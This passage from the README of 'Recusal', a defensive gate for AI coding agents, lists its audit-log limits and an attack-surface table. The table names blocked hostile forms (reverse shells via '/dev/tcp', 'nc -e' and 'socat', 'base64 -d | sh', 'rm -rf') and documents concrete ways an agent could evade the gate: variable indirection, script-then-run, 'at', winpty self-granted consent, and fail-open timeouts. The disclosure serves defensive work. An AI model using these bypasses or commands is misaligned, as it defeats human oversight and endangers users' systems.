  `recusal init` writes and every framework gate under `examples/` select it; a caller of
  the library functions has to pass it. Findings a policy returns are never rewritten, so
  a policy that puts a secret in its own finding message still records it.
- **An audit entry written before 0.14.0 with integer keys does not verify.** Up to
  0.13.1 the entry hash covered the entry in memory, and a reader hashes it as stored, so
  an `action` or `control` value with integer keys (`{1: "a", 10: "c"}`) failed
  `recusal audit verify` as `content tampered` on a log nobody had touched. 0.14.0 hashes
  the stored form. Entries of plain JSON with string keys were never affected and hash as
  before; an integer-keyed entry already on disk from an earlier version still fails, and
  that failure is not evidence of tampering.
- `recusal.audit` is **tamper-evident, not tamper-proof**: the hash chain detects in-place
  edits and reordering, but the digest is unkeyed, so an attacker with write access can
  truncate the tail or rewrite the whole chain unless the head is anchored somewhere they
  cannot reach. Three anchoring controls ship for exactly that, and none is on by default:
  `AuditLog(..., sinks=[...])` mirrors every committed entry, inside the append lock, to any
  object with a `write(entry)` method (`recusal.AuditSink`, structural), and a sink failure
  raises out of `append`, so the hook fails closed to a deny rather than adjudicating off the
  record; entries carry `seq` and `hash`, so a sink holds the external head `(seq + 1, hash)`
  verbatim, and each sink is handed a copy of its own, the entry as the file stores it, as
  is the caller of `append`, so a sink or a caller that changes its copy changes nothing
  another sink receives and nothing the log holds; `AuditLog(path, verify_on_open=True)` refuses (`AuditIntegrityError`) to extend a
  file that fails strict verification, and `expected_head=(count, hash)` refuses truncation, a
  tail-suffix rewrite, and forged appends against a head you hold elsewhere. `verify(...,
  expected_head=...)` applies the same check to entries you already have. Without an anchor a
  truncated tail is still a self-consistent chain, and that boundary is regression-locked by
  test. File-backed appends support concurrent processes through an inter-process lock
  (`<path>.lock`); the in-memory `entries` mirror remains process-local, so under concurrency
  verify the file, not one process's mirror.
- **`recusal audit check` checks a log against a checkpoint you supply, and exit 0 with
  `VERIFIED` does not mean a witness of yours saw the history.** (0.23.0.) Beside an
  `as_given` checkpoint (a `COUNT:HASH`, or a C2SP checkpoint with no signature) or an
  `authenticated` one (its log's signature verifies under a key you gave, and no witness was
  required), the history reads `VERIFIED` and the command exits 0; the qualifier after the
  semicolon says which it is. Only `witnessed`, with `--witness` and that witness's key, says
  a witness of yours cosigned it: the command cannot tell where a checkpoint came from. Even
  witnessed, the check does not show a record the operator never writes, records held back
  from your witness and left out of the log handed over, an entry written false and then
  delivered, or a witness that colludes with the operator, and a witness key the operator gave
  you passes as yours. [`docs/CLI.md`](docs/CLI.md#when-the-operator-is-the-one-you-check)
  gives each attempt with what the command shows.
- **Verify the artifacts you install.** The releases carry build provenance naming the
  reusable builder workflow, Sigstore signature bundles, and PyPI's own PEP 740 attestation.
  [`docs/VERIFY.md`](docs/VERIFY.md) is the procedure, with a negative control for each check
  and an explicit statement of what none of it establishes.
- **Authorization checks verify supplied evidence; they do not own state.** (0.9.0,
  `recusal.authorization`.) Three limits, stated so nobody infers more: (1) a runtime label
  is a claim, not an identity. The Claude Code hook records `agent_id`, `agent_type` and
  `permission_mode` from the event as `runtime_*` keys with provenance
  `claude_pretooluse_event`, outside the control identity, and the principal dimension
  passes only through a trust rule you supply mapping a label to a configured principal;
  with no rule it refuses. (2) Expiry, budget and replay compare against the `now`,
  `calls_so_far` and `used_nonces` you hand in. Nothing here reserves a slot or consumes
  a nonce, so two callers that both observe `calls_so_far=2` under `max_calls=3` both
  pass, both execute, and the final count is 4; trustworthy clocks and atomic state
  transitions stay yours, and a test pins that limit so the docs cannot drift past it.
  (3) A `DecisionReceipt` is a SHA-256 digest over canonical bytes: tamper-evident when
  its digest or audit head is anchored somewhere the writer cannot reach, not an identity
  assertion, and not authenticated by its digest alone. No key, no signature, by design,
  until a real deployment needs portable verification across a trust boundary.
- **Hook timeout is fail-open unless the registration and the Claude Code version both
  close it.** Claude Code documents the default outcome: a `PreToolUse` command hook
  canceled at its timeout (600 seconds unless the registration sets `timeout`) "doesn't
  block the tool call. The call continues through the normal permission flow, so don't
  count on a stalled hook to act as a gate" ([hooks reference](https://code.claude.com/docs/en/hooks#timeouts)).
  A registration that sets `"onFailure": "block"`, which `init` writes and the plugin
  carries since 0.12.4, turns that outcome into a block on Claude Code 2.1.295 and later;
  an older registration, or an older Claude Code, keeps the fail-open outcome, and `doctor`
  names a registration that lacks the field. Recusal therefore describes hook timeout as
  fail-closed only under those two conditions. Its shipped policies adjudicate most calls in
  milliseconds, and the deny-list's reading of a call is bounded (65,536 entries read,
  1,048,576 names compared, 65,536 names resolved and 6,000,000 steps of following its
  moves for each line, 256 copies of a reading made from its loops, and 15 seconds from
  disk and 30 seconds reading and judging for the call; past any of them the call is
  refused, past the steps as `too_much_work`; the 30 seconds are checked at each counted
  step of the reading, between other pieces of the work, and once more as judging ends, so a
  call that is past them is refused, as `too_slow_to_judge`, and the work budget stops a line's work early; the smaller limits
  past which it reads less and refuses nothing are stated above); on
  Codex the gate process, when it reads the call itself and fails closed, as the gate
  `init` writes does, refuses a call whose policy and audit record have not finished in 45
  seconds and ends, inside Codex's 60-second hook limit; it acts between the interpreter's
  steps, so one long call into C code (a regex match, a read from a hung disk) delays it
  until that call returns, and the deny-list keeps each such call short (a command value
  over 4,096 characters is refused before any reading of it; a path or other string is
  read in full, each of its readings worked out once);
  a custom policy that can stall is a policy that can be bypassed, and a
  native deny rule is the layer for anything that must hold even then. (An Agent SDK
  callback hook that exceeds its timeout blocks the call; that is a different hook family.)
- **A short command can hold the gate (Beta).** A short command that sets a variable to
  itself many times can hold the gate for seconds or longer and use gigabytes of memory, and a
  line with texts nested deep inside one another takes longer to judge than a plain one; run
  the gate where its time and memory are limited, and register it so that a hook that times
  out blocks the call.
- **One validation that remains open.** It needs an environment this project's maintainer
  does not have, and it is a precondition for 1.0 in [`STABILITY.md`](STABILITY.md):
  **the enterprise managed-settings patterns**: managed-hook distribution, a force-enabled
  managed plugin, native-deny versus hook-deny precedence in practice, and Claude
  sandboxing plus the hook on macOS/Linux ship as written procedures that have never been
  executed anywhere. A report from a real deployment, with the OS, the Claude Code version,
  and the verbatim transcript, is the contribution that closes it.

## Attack surfaces, and how this is architected for them

Recusal is a **reference architecture** for governing autonomous agents, not a turnkey
production security product. The table shows the surfaces the design addresses, the
architectural response, and the honest limit you own. Where a row cites a recipe, see
[`docs/COOKBOOK.md`](docs/COOKBOOK.md); the dogfood hook
[`.claude/hooks/recusal_gate.py`](.claude/hooks/recusal_gate.py) is a thin shim over the
deny-list engine, which lives in the installable package as `recusal.deny_list`
(`deny_list_policy(...)`), so it is versioned and unit-tested rather than copy-pasted.
A call keeps what it works out for itself and takes the folder the gate runs in once, as it
begins; one policy object may be called from several threads. What was tested is
`test_two_threads_that_share_a_policy_are_judged_as_each_alone` and
`test_the_gate_judges_in_the_thread_it_runs_in` (`tests/test_deny_list_calls_at_once.py`),
and no more is promised.

| Attack surface | How this is architected for it | Honest limit (your job) |
|---|---|---|
| **A model grading its own work** (the core risk) | No model in the decision path; `compute_verdict` is deterministic, replayable, and can refuse (`PASS`/`RETRY`/`FAIL`). An independent verifier the builder cannot talk out of it. | The verdict is only as good as the evidence you gather. |
| **Destructive tool call** (`rm -rf`, unscoped `DELETE`, secret-file write) | A `PreToolUse` hook adjudicates every call and denies before it runs; the deny holds even under `bypassPermissions`. | You define the policy; the shipped ones are examples. |
| **Obfuscated / evasive shell** (spacing, quoting, escapes, `$IFS`, `base64 -d \| sh`, pipe into `python`/`perl`/`ruby`/`node`, reverse shells `/dev/tcp` / `nc -e` / `socat EXEC:`, Windows `rd`/`del`/`Remove-Item`) | The hook normalizes and de-obfuscates the command, runs its destructive, secret *and* self-protect checks against the de-obfuscated command and three path readings, and refuses recursive `rm` even without `-f`; red-team tested in `tests/test_dogfood_redteam.py` and the wider `tests/test_subversion_hook.py`. | A deny-list **cannot** catch a command whose name is built at runtime (hex/char-codes/`eval`/variable indirection) or run inside an interpreter (`python -c`, `python script.py`), nor a dangerous option in the forms named above. Use **allowlist mode** (`recusal.claude_code.allowlist_policy`; [`COOKBOOK.md`](docs/COOKBOOK.md) recipe 11), which *does* defeat these, for high-stakes tools. Both the deny-list limit and the allowlist's closure of it are pinned as tests. |
| **Denial of service** (huge or pathological command, ReDoS) | A length cap refuses an over-long command rather than adjudicating it, and the matchers are bounded so a long adversarial input can't trigger catastrophic backtracking; both are timed in the red-team suite. | A length cap is blunt; tune it to your commands. A short command can still hold the gate, as said under "Things worth knowing". |
| **Disabling the gate itself** | The hook refuses the edits *and deletions* it reads of its own kill-switch, the settings and hook scripts (`.claude/settings*`, `.claude/hooks/**`), the in-repo `recusal/` **enforcement package** the hook imports and delegates every decision to (poisoning `recusal/*.py` would neutralize the gate on the next tool call), `.git/hooks/**` / `git config core.hooksPath`, *and* moving or removing the `.claude` / `.git` control directory itself, via `Write`/`Edit`, via Bash (`rm`/`mv`/`del`/redirects/inline-script writes, and creating a file there with `touch`/`mkdir`/`md`/`mkfifo`/`mknod`), *and* via any other non-read tool: a generic guard refuses any non-read-only tool (an MCP filesystem tool) whose inputs reference a protected control path, matched against the de-obfuscated command and three path readings so quote-splitting, a backslash-escape, or a Windows separator cannot slip past. Pinned in `tests/test_dogfood.py`. The default deny-list also refuses removing the `recusal` package (and the `recusal-*` adapters, whose names contain it) through pip, uv, `uv tool`, pipx, poetry, pdm, pipenv, conda, mamba and micromamba, and installing or shadowing it through pip and uv; `claude plugin` or `codex plugin` with `uninstall`, `remove`, `rm`, `disable` or `delete` and the `recusal-gate` plugin or the `recusal` marketplace (or `--all`); and writes to Claude Code's plugin records, `.claude/plugins/installed_plugins.json` and `.claude/plugins/known_marketplaces.json`. It refuses starting a nested Claude Code without the gate: `claude` with `--bare`, `--safe-mode`, `--restricted`, a `--setting-sources` list that leaves out `user`, `project` or `local`, or `"disableAllHooks": true` in the line (inline in `--settings` or in a file the line writes), and `CLAUDE_CONFIG_DIR`, `CLAUDE_CODE_SIMPLE`, `CLAUDE_CODE_SAFE_MODE` or `HOME` set for the `claude` the same line starts, or the first three saved for later sessions (`setx`, the user's environment, `launchctl setenv`), as the Codex rules read `CODEX_HOME`. `trash`, `gio trash`, `srm` and `rimraf` are read as `rm` is for these files and folders, and so is the place that `tar`, `unzip`, `wget`, `scp`, `ditto`, `split`, `patch`, `python -m zipfile -e` and the `w` of `sed` write to. Where the gate runs from a virtual environment, a command that moves its folder, copies another over it, links another in its place or clears it (`mv .venv old`, `python -m venv --clear .venv`) is refused too, on both hosts. An agent's attempt to install or reinstall the gate (`pip install recusal`, `claude plugin install recusal-gate@recusal`) is refused on purpose, because a reinstall can downgrade it, and the gate judges only the agent's calls, never what a person types in their own terminal. Pinned in `tests/test_deny_list_self_off_switch.py`. | Same deny-list caveat. The lists of programs are closed: another program that removes files or unpacks an archive can pass, and so can one of these with an option of its own that removes, or started by a runner or in a loop the gate does not follow. The names inside an archive are not read. The gate's environment is guarded as one folder: a line can pass where a wildcard, a variable or a link stands for its name, where a folder above it is moved with it or one inside it is moved, or where a program the gate does not read for it removes it. A removal that names no package (`pipx uninstall-all`, `uv tool uninstall --all`) is not read, nor are npm, brew and the system managers, none of which holds the gate; nor is a `--settings` file the line does not write read; the allowlist path refuses by default (choose it for narrow high-stakes channels, see the posture note in the README). This covers the dogfood hook, which runs the gate from in-repo source; an adopter who `pip install`s `recusal` into site-packages keeps the enforcement code outside the governed tree entirely. A bare interpreter (`python file.py`) is allowed to *run* the hook; only its inline-code forms (`python -c`) are gated. Allowlist mode refuses bare interpreters outright. A call made from inside a folder that controls the gate (`.claude`, `.codex`, `.git`, `site-packages`, `dist-packages`, a `recusal` folder holding neither `.git` nor `pyproject.toml`, Codex's folder, the gate's virtual environment) names its files bare (`echo x > settings.json` in `.claude`), so both the Claude Code and the Codex gate refuse it there, before any policy and in every posture (`claude_code_protected_cwd`, `codex_protected_cwd`), unless it is a read-only tool or a `Bash` line that is exactly one `cd`, `pwd`, `ls`, `cat`, `head`, `tail` or `grep` with no chaining, redirection, substitution or backgrounding; the policy still judges what gets past. Pinned in `tests/test_control_cwd_guard.py`. Claude Code keeps the folder a `cd` moved its shell to, so inside one of these folders its gate refuses every other tool, `Write` and `Edit` with an absolute path elsewhere, MCP tools, `Skill` and the plan and question tools included, until the agent runs `cd ..`; a `cd` into a `recusal` folder, `site-packages` or the gate's virtual environment has the same effect. Claude Code's `PowerShell` tool was not observed with the guard, so there it passes only one `cd` or `Set-Location` to a literal path written in printable ASCII (PowerShell reads the curly single quotes as a quote too). An alias or a function the shell defines under one of the seven names runs in its place. The Claude Code gate reads a credential store's name as the call writes it, not from the event's folder: inside Codex's folder `cat auth.json` is not refused (`cat .codex/auth.json` is), nor is `cat .credentials.json` inside `~/.claude`; the Codex gate, which moves into the call's folder, refuses the first. |
| **A settings file that loosens the gate** (`.recusal.json`) | Only the file in the home folder can loosen (`allow`), and only by the cleanup entries this release knows: a recursive `rm` of `build`, `dist` or `node_modules` directly under the project root, and, as its own entry, `git clean` with one or more of `-f`, `-d`, `-x` and no path (not `git clean` with no option, nor with `-i`). A project's file can only tighten (`protect`, `refuse`), so a repository someone clones cannot loosen the gate, and a project's `protect` entry over a cleanup folder wins. A file tool, a patch or a shell line that would change either file is refused: it is a control path. Granting cleanup is an operator's act: `recusal init --allow-cleanup yes` writes the home file with the permissions of whoever runs it, only after a yes typed at an interactive terminal (stdin and stdout both a terminal; on Windows, a console), however it is started, and it writes only a file the gate's own reader accepts, or nothing. With no terminal it writes nothing and exits 1, naming the entry a person can add to the home file by hand. Run by the agent where it could grant (an answer other than `no`, or none), `recusal init` is also refused (`consent_self_grant`) in its plain forms: by any path, through `python -m`, `py -m`, `uvx`, `pipx run`, `uv run` and the other launchers the deny-list reads, with words from stdin (`xargs`), with a word the shell rewrites as its answer, and under a program that gives it a terminal (`tmux`, `script`, `expect`, `su`, `Start-Process`). Pinned in `tests/test_init_cleanup_question.py` and `tests/test_consent_self_grant.py`. A file that cannot be read (invalid, ambiguous, over 65,536 bytes or 64 entries in a list) refuses every call, naming the file and the place, never its contents. Where a cleanup entry applies, Recusal stops refusing and the host's own permission checks still decide; the record names the entry. Pinned in `tests/test_settings.py` and `tests/test_developer_day.py`. | The cleanup promise is about the path the call names, read without opening the disk: a `build` that is a link to somewhere else is outside it. A `protect` entry matches a path a call names as written, or as read from the folder the call runs in and each folder the line moves into (`cd`, `pushd`, `Set-Location`), with `~`, `$HOME`, `$PWD`, `$(pwd)` and their other spellings (`${HOME}`, `$env:USERPROFILE`, `%USERPROFILE%`, `${PWD}`, `` `pwd` ``, `$(pwd -P)`, `~+`, `${PWD%/}`, `%CD%`, `$(Get-Location)`), a bare `cd` as the home folder, a Git Bash drive on Windows (`/c/`), a `\\?\` prefix, PowerShell's `FileSystem::` and `-Path:` forms, an NTFS stream after a name and trailing dots or blanks read; it does not match a path made by a wildcard, a brace list or any other variable or command output the line does not set (`${PWD%/*}`, `$(git rev-parse --show-toplevel)`), a Windows short name (`INFRA~1`), a value glued to a one-letter option (`curl -sSoinfra/a.tf`), a path PowerShell joins from pieces or writes in its curly quotes, a write or a removal by a program the gate does not read for these entries, among them the unpackers and the removers it reads for its own files alone, a copy or link onto a folder that holds a protected one (`cp -r new .github` where `.github/workflows/` is protected), or a write by any file tool other than Write, Edit, MultiEdit, NotebookEdit and `apply_patch`. A variable the line sets is read in its plain forms (`d=infra; echo x > $d/a.tf`), not in every form (`d=inf; echo x > ${d}ra/a.tf` passes). An application that embeds the policy and calls it with a tool input naming its own folder is judged from its process's folder; the Claude Code hook reads the event's `cwd` for the settings without moving there, and the Codex hook moves into it. Composed beside another policy, the settings policy cannot know the other's answer: a call the other refuses is denied with the grant on its record. A gate written before 0.22 ignores the file; `recusal doctor` and `recusal init` warn where one sits beside a settings file. An embedded policy reads the files once, when it is built: an edit, a revoked permission included, applies to a policy built after it. A host that gives the agent a terminal it can type into can answer `init`'s confirmation: Codex, when a call asks for a terminal, keeps the program open and sends it later input through `write_stdin`, which no hook sees, and the hook is not told whether a terminal was asked for; there the gate refuses the plain forms, not a form the check does not read (a name the shell completes or computes, a brace list, a runner it does not name). A command check protects the tool calls it reads: code the agent runs that calls the writer itself is not refused; a script the agent writes and then runs (`echo 'recusal init --allow-cleanup yes' > s.sh && bash s.sh`) or `at` (`echo 'recusal init --allow-cleanup yes' \| at now`) is not read; started that way, `init` has no terminal and writes nothing, but code the agent runs can open a terminal of its own and answer the question (tested on Windows: a script driving `init` through the `winpty` module's console wrote the grant), which is beyond a command check; and nothing in it can tell an operator from a process running as that operator. Operator-only consent against same-account code needs the home file and the administrative writer kept from the agent by the OS or the host. Where the home `.recusal.json` is already a link to a file under another name, the gate protects the name, not the target: 0.22.2's grant replaced such a link with a file, as a side effect, and 0.23.0 writes through it. |
| **Ungated side-channel tool** (an MCP shell / filesystem tool used instead of `Bash`/`Write`) | Any tool carrying a command under a command-like key (`command`/`cmd`/`shell`/`script`, matched **case-insensitively and at any nesting depth**, with argv-array values joined) gets the command analysis of `Bash`, read for either shell; the kill-switch guard above covers filesystem-style tools. | The command-key *names* and the read-only-tool allowlist are conventions; map *your* MCP tools to the policy explicitly. A command under another key is not read as one, `commands` and `cmds` among them, and a list of words loses its quotes when it is joined (above). A read-only MCP tool that references a protected path is refused (safe-side false positive). |
| **Malformed / drifted hook envelope** (non-object JSON, missing `tool_name`, non-dict `tool_input`) | Fails **closed** to `deny` by default instead of normalizing and continuing. | `fail_closed=False` opts out. |
| **Rewritten MCP control plane** (`.mcp.json` server command swapped, `mcp-manifest.json` rewritten to redefine "approved") | The manifest pins each server's **launch specification** and `verify` compares it **before** launching, so a swapped command is refused without executing the replacement (pinned by an adversarial marker test); the first pin requires `--approve-server-launch`; the default deny-list protects `.mcp.json` and `mcp-manifest.json` as kill-switch-rank paths; `manifest_policy` fails closed on a deleted/corrupt manifest; stdio servers observe under a minimal environment by default. | Identity is template-level: env and header value TEMPLATES are pinned, and manifest v5 also fingerprints server INSTRUCTIONS (the `initialize` result, or `server/discover` on an MCP 2026-07-28 server) when the observation carries them (legacy tools-only dumps explicitly retain NO instruction-integrity claim; the rich `--from` shape establishes it). Outside the artifact: the operator-shell values behind `${VAR}` references; under a template-only (`null`) pin, PATH/registry resolution (pin package versions in the args) and executable bytes - `pin --resolve-executable` (manifest v7) closes the first-process-image half of that by pinning the resolved `{path, sha256}`, while interpreter script arguments and launcher-fetched packages stay behind the template; resolved environment values; actual credentials, generated headers, and actual OAuth grants (only configured template/policy fields are pinned); Claude's effective server selection and dynamic live-session divergence; MCP prompts/resources/resource-templates/channels/elicitation, and MCP roots (`roots/list` responses - the session launch directory plus additional working directories - and `notifications/roots/list_changed`; Claude working-directory permissions and OS controls own that boundary) - constrain those with Claude managed MCP policy. `manifest_policy` performs runtime-NAME membership authorization at call time; it does not verify declaration or instruction content per call - run `recusal mcp verify` against a fresh observation for that. |
| **Ambiguous / buggy policy evidence** (a finding dict with no status degrading to PASS; a stringified `"passed": "false"` reading as truthy; a policy that raises) | The enforcement adapters adjudicate with `strict=True` and fail closed; `Finding.coerce` reads a string `passed` or `status` against a pass *allowlist*, so `"false"`/`"no"`/`"0"` and any unrecognized token (`"maybe"`) read as a *failure* (not raw truthiness); a raising policy fails closed too. | The lenient no-status default applies only to `compute_verdict` called directly, not at the adapters. |
| **Prompt injection via tool output** | Adjudicate the observation before acting; `classify_failure` routes injected content to `quarantine` deterministically (recipe). | You must actually gate on the screen result. |
| **Data exfiltration** | Egress-allowlist policy refuses outbound calls to non-allowlisted destinations (recipe). | Define the allowlist. |
| **Wrong-subject write** | Subject-guard policy: a write must target the session's active subject (the signature recipe; a real catch in `docs/PROVEN.md`). | Bind the active subject per turn. |
| **Runaway loop / cost** | Tiered action-budget policy (recipe). | The hook is per-call; persist the counter. |
| **Tampering with the audit record** | Hash-chained log detects an edit or reorder of any entry with a surviving successor; `sinks=[...]` mirrors every committed entry to an external holder (a sink failure fails the append closed), `verify_on_open=True` refuses to extend a file that fails verification, and `expected_head=(count, hash)` refuses truncation, tail-suffix rewrite, and forged appends. `recusal audit check` checks a log against a checkpoint you supply, which a witness you run can cosign (`--witness`). | Every anchoring control is opt-in, and an anchor is only as good as the place you keep it: without one, a truncated tail is still a self-consistent chain. The digest is unkeyed, and the in-memory mirror is per-process. Exit 0 with `VERIFIED` from `audit check` does not mean a witness of yours saw the history: only `witnessed` does. |
| **Supply chain (CI)** | Every third-party action in every workflow is pinned to an immutable commit SHA (a moving tag is a rug-pull surface), zizmor audits the workflow files as a blocking CI check, the release workflow reruns the full gate at the exact release commit before building, the build and its provenance attestation run in the reusable `build-dist.yml` workflow (the documented SLSA Build L3 pattern; verify with `--signer-workflow`), and the release artifacts are Sigstore-signed in CI with the bundles attached to the GitHub Release (publish fails closed behind signing). Signed, exactly: the built sdist and wheel plus GitHub's generated tag `.tar.gz` and `.zip` source archives, keylessly, at the release boundary. Only the built sdist and wheel receive build-provenance attestations and publish to PyPI. Not signed: manifests and audit logs, which are hash-integrity artifacts. The kernel needs the standard library alone. A C2SP checkpoint of the audit log is signed with the log's key and cosigned by a witness: where recusal signs one, and where `recusal audit check --key` and `--witness` verify its ML-DSA-44 and Ed25519 signatures, it does so through `recusal/_signing.py`, which needs the witness extra (`pip install "recusal[witness]"`). | The SHAs are updated deliberately, by hand, when an action is upgraded; a same-repo reusable workflow is as isolated as the repository's own change controls. |

The through-line: the design gives you an **independent, deterministic seam that fails
closed** and an honest account of where a deny-list ends and an allowlist must begin. Harden
the policies and the deployment to your own threat model before relying on it in production.
